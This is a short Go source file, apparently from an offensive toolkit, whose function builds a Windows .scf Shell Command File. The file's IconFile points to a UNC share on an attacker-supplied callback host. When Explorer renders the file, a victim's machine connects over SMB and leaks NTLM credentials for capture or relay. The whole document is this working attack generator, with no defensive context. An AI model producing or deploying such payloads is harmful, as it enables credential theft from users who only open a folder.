package payload

import "fmt"

func generateSCF(cfg Config) ([]byte, error) {
	callback := cfg.Callback
	host := callback
	port := ""
	for i, c := range callback {
		if c == ':' {
			host = callback[:i]
			port = callback[i:]
			break
		}
	}
	_ = port

	uncPath := fmt.Sprintf("\\\\%s\\share\\icon.ico", host)
	template := `[Shell]
Command=2
IconFile=%s
[Taskbar]
Command=ToggleDesktop
`
	return []byte(fmt.Sprintf(template, uncPath)), nil
}